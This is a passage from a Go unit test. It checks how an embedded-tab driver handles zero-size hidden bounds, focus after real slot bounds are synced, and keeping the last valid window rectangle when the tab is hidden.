	}

	// Zero-size hidden sync must NOT mark bounds as synced.
	if err := drv.SyncEmbeddedBounds(tab, "main", EmbeddedBounds{X: 0, Y: 0, Width: 0, Height: 0, Visible: false}); err != nil {
		t.Fatalf("SyncEmbeddedBounds(0x0 hidden): %v", err)
	}
	if err := drv.SetNativeWindowVisible(ctx, tab, true); err != nil {
		t.Fatalf("SetNativeWindowVisible(true) after 0x0 sync: %v", err)
	}
	if len(be.focusedTabs) != 0 {
		t.Fatalf("expected 0 FocusEmbeddedTab calls after 0x0 sync, got %+v", be.focusedTabs)
	}

	// Real slot bounds sync marks the tab ready and allows focus.
	slot := EmbeddedBounds{X: 240, Y: 122, Width: 1040, Height: 652, Visible: true}
	if err := drv.SyncEmbeddedBounds(tab, "main", slot); err != nil {
		t.Fatalf("SyncEmbeddedBounds(slot): %v", err)
	}
	if err := drv.SetNativeWindowVisible(ctx, tab, true); err != nil {
		t.Fatalf("SetNativeWindowVisible(true) after slot sync: %v", err)
	}
	if len(be.focusedTabs) != 1 || be.focusedTabs[0] != "tab-bounds-guard" {
		t.Fatalf("expected 1 FocusEmbeddedTab call after slot sync, got %+v", be.focusedTabs)
	}

	// Hiding with 0x0 (e.g. Cmd+K suppression) must preserve last valid non-zero slot rect.
	if err := drv.SyncEmbeddedBounds(tab, "main", EmbeddedBounds{X: 0, Y: 0, Width: 0, Height: 0, Visible: false}); err != nil {
		t.Fatalf("SyncEmbeddedBounds(hide 0x0): %v", err)
	}
	if err := drv.SetNativeWindowVisible(ctx, tab, false); err != nil {
		t.Fatalf("SetNativeWindowVisible(false): %v", err)
	}
	last := be.boundsLog[len(be.boundsLog)-1]
	if last.bounds.Visible || last.bounds.X != slot.X || last.bounds.Y != slot.Y || last.bounds.Width != slot.Width || last.bounds.Height != slot.Height {
		t.Fatalf("expected hidden bounds preserving last valid slot %+v, got %+v", slot, last.bounds)
	}
}
